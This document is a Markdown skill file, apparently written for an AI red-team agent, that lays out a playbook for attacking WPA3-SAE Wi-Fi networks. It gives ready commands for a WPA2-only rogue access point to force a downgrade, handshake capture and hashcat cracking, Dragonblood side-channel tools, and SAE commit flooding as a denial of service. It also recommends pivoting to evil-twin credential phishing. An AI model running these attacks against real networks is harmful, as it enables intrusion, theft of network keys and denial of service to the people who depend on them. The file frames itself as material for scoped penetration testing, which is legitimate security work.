---
name: offensive-wpa3-sae
description: 'Attacks WPA3-Personal / SAE (Simultaneous Authentication of Equals) Wi-Fi,
  the Dragonfly-derived handshake that removes the offline-crackable WPA2 4-way exchange.
  Covers the three paths that still work: transition-mode (mixed WPA2/WPA3) downgrade to
  recover a crackable 4-way handshake, the Dragonblood side-channel family (timing and
  cache leaks — CVE-2019-9494/9495/13377/13456 — that partition the password), SAE commit
  flooding for AP CPU exhaustion, and the 6 GHz / Wi-Fi 6E reality (PMF mandatory, no
  transition mode, so downgrade is dead there). Encodes the honesty gate: a pure-WPA3 AP
  with a patched stack is NOT offline-crackable — say so and pivot. Use when a target
  advertises WPA3-SAE, when deciding whether a WPA3 network is actually attackable, or when
  validating a Dragonblood claim. Activates for AKM SAE (00-0F-AC:8), transition-mode BSSIDs,
  Dragonblood, dragontime/dragondrain/dragonforce, and hostapd/wpa_supplicant SAE versions.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- WPA3
- SAE
- dragonblood
- transition-mode
- wireless
- handshake
- side-channel
- 6GHz
- ATT&CK-T1557
- ATT&CK-T1040
- ATT&CK-T1110.002
- ATT&CK-T1600
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1040
- T1110.002
- T1600
related_skills:
- offensive-wpa2-psk
- offensive-evil-twin
- offensive-wpa-enterprise
- offensive-deauth-disassoc
---
# Offensive: WPA3 / SAE Attacks

## When to Use

Use this skill when a target network advertises **WPA3-Personal (SAE)** and you need to decide
whether it is realistically attackable, then execute the path that fits. WPA3 replaced the
WPA2 4-way PSK handshake — whose PMKID / EAPOL capture cracks offline — with **SAE**, a
password-authenticated key exchange (PAKE) that leaks nothing crackable to a passive listener.
The naive "capture and hashcat" workflow does not apply.

Three surfaces remain, in order of practicality:

- **Transition mode (mixed WPA2/WPA3)** — by far the most common real bug. The AP advertises
  *both* PSK and SAE for backward compatibility, so a WPA2-only rogue clone strips WPA3 off a
  connecting client and yields a crackable 4-way handshake.
- **Dragonblood side channels** — timing and cache leaks in unpatched SAE stacks (hostapd /
  wpa_supplicant < 2.10, many embedded APs) that partition the password space for an offline
  dictionary attack.
- **SAE commit flooding** — a denial-of-service / CPU-exhaustion primitive, not a key recovery.

**Authorization:** RF attacks radiate beyond the target's walls. Confirm the SSID/BSSID and
the physical area are in written scope, and that active RF (rogue APs, deauth, commit floods)
is permitted — many engagement rules of engagement forbid client-side deauth.

## Prerequisites

- A monitor-mode-capable adapter (Atheros AR9271, MediaTek MT7612U, or Alfa AWUS036ACM for
  5 GHz; a 6 GHz-capable card for Wi-Fi 6E targets).
- `aircrack-ng` suite, `hcxdumptool` + `hcxtools`, `hashcat`, `hostapd`, `wpa_supplicant`.
- Vanhoef's Dragonblood tools (`git clone https://github.com/vanhoefm/dragonblood`).
- The target's AP vendor/firmware or hostapd version (drives Dragonblood applicability).

## The Reality Gate (read first — non-negotiable)

**A pure-WPA3 AP running a patched SAE stack (hostapd/wpa_supplicant ≥ 2.10) is not offline-
crackable.** This is the grounding discipline for WPA3: do not report "WPA3 cracked" unless you
have actually recovered the PSK or downgraded a real client.

**NOT an attack result:**
- Merely *observing* SAE in the RSN IE — that is the protocol working as designed.
- A version banner that *maps* to a Dragonblood CVE — a CVE match is a hypothesis, not a
  recovered password. Patched backports exist; vendor version strings lie.
- A successful commit flood — that is a DoS, report it as availability impact, not key recovery.

**IS an attack result:**
- A recovered PSK from a transition-mode 4-way handshake cracked in `hashcat`.
- A password confirmed via Dragonblood partitioning against a live, side-channel-leaking AP.
- A rogue-AP association proving a client will downgrade to WPA2.

If the AP is pure WPA3, patched, and on 6 GHz — accept it is not crackable and pivot
(evil-twin captive portal for credential phishing, or another target).

## Workflow

### Step 1 — Confirm WPA3/SAE and detect transition mode
```bash
sudo airmon-ng start wlan0
# Look at the AUTH column: SAE = WPA3, PSK+SAE = transition mode (the win)
sudo airodump-ng wlan0mon --band abg
# Precise AKM read: 00-0F-AC:8 = SAE, 00-0F-AC:2 = PSK. Both present = transition.
sudo iw dev wlan0mon scan | grep -A25 "SSID: TARGET_SSID" | grep -iE "Authentication suites|RSN|PMF"
```
`PMF: required` (Protected Management Frames / 802.11w mandatory) confirms pure WPA3 and
blocks classic deauth; `PMF: capable` (transition) still allows some deauth paths.

### Step 2 — Transition-mode downgrade (the practical path)
Clone the SSID as **WPA2-only** so a connecting client negotiates the crackable handshake:
```bash
cat > rogue.conf <<'EOF'
interface=wlan0
driver=nl80211
ssid=TARGET_SSID
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=placeholder123
EOF
sudo hostapd rogue.conf
# In parallel, capture the 4-way handshake a downgraded client produces:
sudo hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1
```
Then crack offline exactly as WPA2:
```bash
hcxpcapngtool -o hash.hc22000 capture.pcapng
hashcat -m 22000 hash.hc22000 /usr/share/seclists/Passwords/wpa.txt
```

### Step 3 — Dragonblood side channels (unpatched stacks)
```bash
git clone https://github.com/vanhoefm/dragonblood && cd dragonblood
# Timing leak across MODP groups (server-side SAE timing oracle)
sudo python3 dragontime -i wlan0mon -a AP_MAC -c CLIENT_MAC --group 22
# Cache-based leak (CVE-2019-9494) requires local code exec on a victim — note the constraint
# Password partitioning: feed collected side-channel measurements + dictionary
sudo python3 dragonforce --measurements timing.log --dictionary wordlist.txt
```
Dragonblood is viable mainly against embedded/IoT APs and old hostapd; measure, don't assume.

### Step 4 — SAE commit flooding (DoS only)
```bash
sudo python3 dragondrain -i wlan0mon -a AP_MAC -r 100   # 100 commit frames/s → AP CPU spike
```
Report as an **availability** finding. It does not recover keys.

### Step 5 — 6 GHz / Wi-Fi 6E check
If the target operates in 6 GHz, the spec forbids transition mode and mandates PMF + SAE.
Step 2 is dead there. Confirm the band and stop chasing downgrade:
```bash
sudo iw dev wlan0mon scan | grep -E "freq: 5[9-9][0-9]{2}|freq: 6[0-9]{3}|freq: 7[0-1][0-9]{2}"
```

## Transition-Mode Downgrade Reference

| Client behavior | Downgrade outcome |
|-----------------|-------------------|
| WPA3-only STA (Wi-Fi Alliance "WPA3-only" mode) | Refuses WPA2 rogue — downgrade fails |
| Transition-capable STA (default on most devices) | Associates to WPA2 clone → crackable handshake |
| Managed/MDM-locked STA | May pin WPA3; test one device, don't assume the fleet |
| 6 GHz association | No transition mode by spec — downgrade impossible |

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a version guess:

1. **What did you actually recover or force?** A cracked PSK (show the `hashcat` hit), a
   confirmed client downgrade (show the rogue-AP association + captured EAPOL), or a measured
   side-channel leak that yielded the password. A CVE-version match alone is not a finding.
2. **What does the victim lose?** Full network key (all traffic decryptable, lateral entry) vs.
   a temporary DoS (availability only). Severity differs enormously — state which.
3. **Reproducible in scope?** The BSSID is live, PMF status is as recorded, a client actually
   downgrades (not just "should"), and a second operator can repeat it from these steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **SAE** | Simultaneous Authentication of Equals — WPA3's Dragonfly PAKE; leaks nothing offline-crackable |
| **Transition mode** | AP advertises both WPA2-PSK and WPA3-SAE for compatibility — the primary attack surface |
| **Dragonblood** | Vanhoef/Ronen side-channel family (CVE-2019-9494/9495/13377/13456) partitioning the SAE password |
| **PMF (802.11w)** | Protected Management Frames — mandatory in WPA3; blocks classic deauth |
| **AKM 00-0F-AC:8** | The RSN Authentication Key Management suite selector that identifies SAE |
| **H2E** | Hash-to-Element — the newer SAE PWE derivation that closes several Dragonblood timing leaks |

## Tools & Systems

- **airodump-ng / iw** — identify SAE vs transition mode and PMF status from the RSN IE
- **hostapd** — WPA2-only rogue clone for transition-mode downgrade
- **hcxdumptool + hcxtools** — capture and convert the downgraded 4-way handshake to `hc22000`
- **hashcat -m 22000** — offline crack of the recovered WPA2 handshake
- **dragonblood (dragontime/dragondrain/dragonforce)** — side-channel measurement, DoS, and partitioning

## Common Pitfalls

- **Calling SAE-in-the-RSN-IE a vulnerability.** That is WPA3 working. Only transition mode,
  an unpatched stack, or a downgradable client is exploitable.
- **Trusting version→CVE mapping.** Vendors backport fixes without bumping the banner; H2E
  neutralizes most timing leaks. Measure the side channel, don't infer it.
- **Deauthing a PMF-required AP.** Management frames are protected — classic deauth silently
  fails on pure WPA3; you need a transition-mode or non-PMF path.
- **Reporting a commit flood as a "crack."** It is a DoS. Mislabeling it inflates severity and
  burns credibility.
- **Assuming the fleet downgrades because one device did.** WPA3-only and MDM-pinned clients
  refuse the rogue — test the actual in-scope devices.

## Related Skills & Chains

- **offensive-wpa2-psk** — the downgraded transition-mode handshake is cracked with the exact
  WPA2 PSK workflow.
- **offensive-evil-twin** — when WPA3 is uncrackable, pivot to a captive-portal credential
  clone instead of key recovery.
- **offensive-wpa-enterprise** — enterprise WPA3 (SAE + 802.1X) shifts the attack to EAP relay
  and RADIUS, not the PSK.
- **offensive-deauth-disassoc** — client eviction to force re-association (only where PMF is
  not required).

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (Vanhoef & Ronen, "Dragonblood", 2019) and the IEEE 802.11-2020 / Wi-Fi Alliance
WPA3 specifications.*
